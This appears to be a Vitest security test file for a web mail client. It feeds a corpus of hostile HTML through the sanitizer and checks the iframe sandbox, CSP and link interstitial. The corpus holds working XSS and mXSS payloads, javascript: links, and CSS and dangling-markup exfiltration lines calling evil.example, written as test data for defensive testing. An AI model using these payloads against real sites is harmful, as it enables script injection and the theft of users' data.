// Rendering probes: extra hostile-HTML corpus against the real sanitizer (DOMPurify + our hooks) in jsdom, plus static checks
// of the frame sandbox, the app CSP and the link interstitial. Lives in apps/web (needs the DOM); the API-side probes are in
// tests/security/. Known weaknesses are `it.fails(...)`: they PASS while the weakness exists and start FAILING once fixed.
import { describe, expect, it } from "vitest";
import frameSrc from "./ui/MessageFrame.tsx?raw";
import interstitialSrc from "./ui/LinkInterstitial.tsx?raw";
import indexHtml from "../../index.html?raw";
import { buildFrameDocument, frameCsp, sanitizeComposerHtml, sanitizeEmailHtml } from "./sanitize";
import { describeTarget, escapeUnsafe, parseInterstitial } from "./ui/LinkInterstitial";

const BASE = "http://localhost:5173";
const clean = (html: string, allowRemoteImages = false) => sanitizeEmailHtml(html, { linkBase: BASE, allowRemoteImages });

/** Parses sanitizer output (inert: jsdom runs no scripts) and returns the list of policy violations. */
function violations(html: string, afterConsent = false): string[] {
  const doc = new DOMParser().parseFromString(`<!doctype html><body>${html}`, "text/html");
  const bad: string[] = [];
  for (const el of doc.body.querySelectorAll("*")) {
    const tag = el.tagName.toLowerCase();
    if (["script", "iframe", "frame", "object", "embed", "form", "input", "button", "meta", "link", "base", "svg", "math", "video", "audio", "source", "template", "noscript", "title", "head"].includes(tag)) bad.push(`<${tag}>`);
    for (const a of Array.from(el.attributes)) {
      const name = a.name.toLowerCase();
      const value = a.value;
      if (name.startsWith("on")) bad.push(`${tag}[${name}]`);
      if (["srcset", "background", "action", "formaction", "ping", "poster", "xlink:href", "data", "dynsrc", "lowsrc"].includes(name)) bad.push(`${tag}[${name}]`);
      if (name === "href" && !value.startsWith(`${BASE}/#/open?u=`)) bad.push(`${tag}[href=${value.slice(0, 40)}]`);
      if (name === "src" && !/^data:image\/(?:png|jpe?g|gif|webp);base64,/i.test(value) && !(afterConsent && /^https:\/\//i.test(value))) bad.push(`${tag}[src=${value.slice(0, 40)}]`);
      if (name === "style" && /url\s*\(|expression|@import|\\|javascript:|image-set|behavior|binding|position\s*:\s*(fixed|sticky)/i.test(value)) bad.push(`${tag}[style=${value.slice(0, 50)}]`);
    }
    if (tag === "style" && /url\s*\(|@import|expression|\\|image-set|behavior|binding|position\s*:\s*(fixed|sticky)/i.test(el.textContent ?? "")) bad.push(`<style>${(el.textContent ?? "").slice(0, 50)}`);
    if (tag === "a" && el.hasAttribute("href")) {
      if (el.getAttribute("target") !== "_blank") bad.push("a[target]");
      const rel = el.getAttribute("rel") ?? "";
      if (!/noopener/.test(rel) || !/noreferrer/.test(rel)) bad.push("a[rel]");
    }
  }
  return bad;
}

const CORPUS: [string, string][] = [
  ["mXSS svg style", '<svg></p><style><a id="</style><img src=1 onerror=alert(1)>">'],
  ["mXSS math mglyph", '<math><mtext><table><mglyph><style><!--</style><img title="--&gt;&lt;/mglyph&gt;&lt;img&Tab;src=1&Tab;onerror=alert(1)&gt;">'],
  ["mXSS noscript", '<noscript><p title="</noscript><img src=x onerror=alert(1)>">'],
  ["mXSS form nesting", "<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(1)>"],
  ["mXSS select/template", "<select><template><style></select><img src=x onerror=alert(1)></style></template>"],
  ["js href spaces", '<a href="  javascript:alert(1)">x</a>'],
  ["js href entity", '<a href="&#106;avascript:alert(1)">x</a>'],
  ["js href tab", '<a href="jav&#x09;ascript:alert(1)">x</a>'],
  ["js href newline", '<a href="java\nscript:alert(1)">x</a>'],
  ["data href", '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">x</a>'],
  ["blob href", '<a href="blob:https://evil.example/1">x</a>'],
  ["vbscript", '<a href="vbscript:msgbox(1)">x</a>'],
  ["protocol-relative img", '<img src="//evil.example/p.gif">'],
  ["backslash img", '<img src="\\\\evil.example\\p.gif">'],
  ["uppercase scheme img", '<img src=" HTTPS://evil.example/p.gif">'],
  ["img with srcset", '<img src="https://evil.example/a.png" srcset="https://evil.example/b.png 2x">'],
  ["svg data img", '<img src="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+">'],
  ["css url", '<div style="background:url(https://evil.example/x)">x</div>'],
  ["css url uppercase space", '<div style="background:URL (https://evil.example/x)">x</div>'],
  ["css url tab", '<div style="background:url\t(https://evil.example/x)">x</div>'],
  ["css escape", '<div style="background:\\75rl(https://evil.example/x)">x</div>'],
  ["css image-set", '<div style="background:image-set(\'https://evil.example/x\' 1x)">x</div>'],
  ["css webkit image-set", '<div style="background-image:-webkit-image-set(url(https://evil.example/x) 1x)">x</div>'],
  ["css cross-fade", '<div style="background:cross-fade(url(https://evil.example/x),red,50%)">x</div>'],
  ["css expression", '<div style="width:expression(alert(1))">x</div>'],
  ["css behavior", '<div style="behavior:url(x.htc)">x</div>'],
  ["css moz-binding", '<div style="-moz-binding:url(x)">x</div>'],
  ["css fixed overlay", '<div style="position:fixed;top:0;left:0;width:100%;height:100%">x</div>'],
  ["css sticky", '<div style="position:sticky;top:0">x</div>'],
  ["style @import", "<style>@import url(https://evil.example/x.css);a{color:red}</style>x"],
  ["style @import no semicolon", "<style>@import 'https://evil.example/x.css' screen{a{color:red}}</style>x"],
  ["style @font-face", "<style>@font-face{font-family:x;src:url(https://evil.example/f.woff)}a{font-family:x}</style>x"],
  ["style media url", "<style>@media screen{a{background:url(https://evil.example/x)}}</style>x"],
  ["style nested media", "<style>@media screen{@media print{a{background:url(https://evil.example/x)}}}</style>x"],
  ["style attribute selector exfil", '<style>input[value^="a"]{background:url(https://evil.example/a)}</style><a>x</a>'],
  ["style comment split", "<style>a{background:ur/**/l(https://evil.example/x)}</style>x"],
  ["style close tag in css string", '<style>a::before{content:"</style><img src=x onerror=alert(1)>"}</style>x'],
  ["style escape in selector", "<style>\\61 {background:url(https://evil.example/x)}</style>x"],
  ["meta refresh", '<meta http-equiv="refresh" content="0;url=https://evil.example">x'],
  ["base", '<base href="https://evil.example/"><a href="/x">x</a>'],
  ["link stylesheet", '<link rel="stylesheet" href="https://evil.example/x.css">x'],
  ["form action", '<form action="https://evil.example/"><input name=a value=b><button>go</button></form>'],
  ["button formaction", '<button formaction="https://evil.example/">go</button>'],
  ["iframe srcdoc", '<iframe srcdoc="<script>alert(1)</script>"></iframe>'],
  ["object data", '<object data="https://evil.example/x.swf"></object>'],
  ["embed", '<embed src="https://evil.example/x.swf">'],
  ["details ontoggle", "<details open ontoggle=alert(1)>x</details>"],
  ["a target top", '<a href="https://evil.example/" target="_top" rel="opener">x</a>'],
  ["a ping", '<a href="https://evil.example/" ping="https://evil.example/p">x</a>'],
  ["table background", '<table background="https://evil.example/x"><tr><td background="https://evil.example/y">x</td></tr></table>'],
  ["id clobbering", '<a id="document"></a><img name="body" src=x>'],
  ["body tag attrs", '<body onload=alert(1) background="https://evil.example/x">x'],
  ["marquee", "<marquee onstart=alert(1)>x</marquee>"],
  ["dangling markup", '<img src="https://evil.example/?leak=<b>secret'],
  ["userinfo link", '<a href="https://paypal.com@evil.example/">paypal.com</a>'],
  ["unicode link", '<a href="https://аррӏе.example/">apple.com</a>'],
];

describe("audit helper (negative control)", () => {
  it("flags unsafe output, so the corpus below is not vacuous", () => {
    expect(violations('<img src="https://x.example/y" onerror="1"><a href="javascript:1">a</a><div style="background:url(x)">b</div>').length).toBeGreaterThanOrEqual(4);
  });
});

describe("sanitizeEmailHtml: hostile corpus (before consent)", () => {
  for (const [label, payload] of CORPUS) {
    it(label, () => {
      const out = clean(payload);
      expect(violations(out.html), out.html.slice(0, 200)).toEqual([]);
      expect(out.html).not.toMatch(/<script|onerror|onload|javascript:/i);
    });
  }
});

describe("sanitizeEmailHtml: after remote-image consent", () => {
  it("only https images survive and only as plain <img> with no-referrer", () => {
    const out = clean('<img src="https://ok.example/a.png"><img src="http://plain.example/b.png"><img src="//proto.example/c.png">', true);
    expect(violations(out.html, true)).toEqual([]);
    expect(out.html).toContain("https://ok.example/a.png");
    expect(out.html).not.toContain("plain.example");
    expect(out.html).not.toContain("proto.example");
    expect(out.html).toMatch(/referrerpolicy="no-referrer"/);
  });
});

describe("composer HTML", () => {
  it("is limited to a tiny tag set with http(s)/mailto links only", () => {
    const out = sanitizeComposerHtml('<div onclick=1>a<script>x</script><img src=x onerror=1><a href="javascript:1">j</a><a href="https://ok.example/">k</a><style>a{}</style></div>');
    expect(out).not.toMatch(/script|onclick|onerror|javascript:|<img|<style/i);
    expect(out).toContain('href="https://ok.example/"');
  });
});

describe("frame isolation (static)", () => {
  it("sandbox never contains allow-scripts, allow-same-origin, allow-top-navigation or allow-forms", () => {
    const sandbox = /sandbox="([^"]*)"/.exec(frameSrc)?.[1] ?? "";
    expect(sandbox.split(/\s+/).sort()).toEqual(["allow-popups", "allow-popups-to-escape-sandbox"]);
  });
  it("frame CSP blocks everything but data:/blob: images until consent, then only adds https: images", () => {
    expect(frameCsp(false)).toBe("default-src 'none'; img-src data: blob:; style-src 'unsafe-inline'; base-uri 'none'; form-action 'none'");
    expect(frameCsp(true)).toBe("default-src 'none'; img-src data: blob: https:; style-src 'unsafe-inline'; base-uri 'none'; form-action 'none'");
    const doc = buildFrameDocument("<p>x</p>", false);
    expect(doc.indexOf("Content-Security-Policy")).toBeLessThan(doc.indexOf("<p>x</p>"));
  });
});

describe("app CSP (index.html meta)", () => {
  const html = indexHtml;
  const csp = /http-equiv="Content-Security-Policy"\s+content="([^"]*)"/.exec(html)?.[1] ?? "";
  const directive = (name: string) => csp.split(";").map((d) => d.trim()).find((d) => d.startsWith(`${name} `)) ?? "";
  it("script execution is limited to same-origin files", () => {
    expect(directive("script-src")).toBe("script-src 'self'");
    expect(directive("object-src")).toBe("object-src 'none'");
    expect(directive("base-uri")).toBe("base-uri 'none'");
    expect(directive("connect-src")).toBe("connect-src 'self'");
    expect(directive("frame-src")).toBe("frame-src 'none'");
  });
  // Known weakness, accepted for now: the parent page allows any https image and inline styles because the srcdoc frame inherits
  // this policy. With script-src 'self' it is not an XSS path, but any future HTML injection in the app shell could exfiltrate
  // through <img src="https://...">, and `frame-ancestors` cannot be set from a <meta>.
  it.fails("the app shell CSP does not allow remote images or inline styles", () => {
    expect(directive("img-src")).not.toMatch(/https:/);
    expect(directive("style-src")).not.toMatch(/unsafe-inline/);
  });
  it.fails("frame-ancestors is delivered (meta CSP ignores it, so a response header is required)", () => {
    expect(csp).toMatch(/frame-ancestors/);
  });
});

describe("link interstitial", () => {
  const hash = (u: string) => `#/open?u=${encodeURIComponent(u)}`;
  it("offers only http, https and mailto", () => {
    for (const bad of ["javascript:alert(1)", "JaVaScRiPt:alert(1)", "data:text/html,x", "blob:https://x/1", "vbscript:x", "file:///etc/passwd", "ftp://x/", "//evil.example/", "  javascript:1", "java\nscript:1"]) {
      expect(parseInterstitial(hash(bad)), bad).toBeNull();
    }
    expect(parseInterstitial(hash("https://ok.example/a?b#c"))?.target.hostname).toBe("ok.example");
    expect(parseInterstitial(hash("mailto:a@b.example"))?.target.protocol).toBe("mailto:");
  });
  it("non-ASCII hosts are shown in punycode form (URL.hostname)", () => {
    expect(parseInterstitial(hash("https://аррӏе.example/"))?.target.hostname).toMatch(/^xn--/);
  });
  it("source: the Open link anchor has noopener/noreferrer and no target; the destination is never fetched by the page", () => {
    const src = interstitialSrc;
    expect(src).toMatch(/rel="noopener noreferrer nofollow"/);
    expect(src).not.toMatch(/fetch\(|XMLHttpRequest|window\.open|location\.(href|assign|replace)\s*=/);
  });
  // Malformed escapes must not throw while rendering; bidi/control characters are shown escaped; IDN shows punycode.
  it("a malformed percent-escape in a mailto link does not throw while rendering, and bidi/control characters are not shown raw", () => {
    const parsed = parseInterstitial(hash("mailto:%zz"));
    expect(parsed).not.toBeNull();
    const target = (parsed as { target: URL }).target;
    expect(() => describeTarget(target)).not.toThrow();
    expect(describeTarget(target)).toBeNull(); // rendered as the "cannot be opened" state
    const bidi = parseInterstitial(hash("mailto:a%E2%80%AEb@x.example?subject=%E2%80%8Fhi%01"));
    const view = describeTarget((bidi as { target: URL }).target);
    expect(view).not.toBeNull();
    const shown = `${view?.host}${view?.rest}`;
    expect(shown).toContain("\\u202E");
    expect(shown).toContain("\\u200F");
    expect(shown).toContain("\\u0001");
    // eslint-disable-next-line no-control-regex -- asserting no raw control/bidi characters remain
    expect(shown).not.toMatch(/[\u200e\u200f\u202a-\u202e\u2066-\u2069\u0000-\u001f\u007f-\u009f]/);
  });
  it("IDN hosts show the Unicode form and the punycode ASCII hostname; escapeUnsafe covers all bidi ranges", () => {
    const view = describeTarget((parseInterstitial(hash("https://аррӏе.example/")) as { target: URL }).target);
    expect(view?.asciiHost).toMatch(/^xn--.*\.example$/);
    expect(view?.host).toContain("аррӏе");
    const all = "\u200e\u200f\u202a\u202b\u202c\u202d\u202e\u2066\u2067\u2068\u2069\u0007\u0085";
    expect(escapeUnsafe(all)).toBe("\\u200E\\u200F\\u202A\\u202B\\u202C\\u202D\\u202E\\u2066\\u2067\\u2068\\u2069\\u0007\\u0085");
  });
});
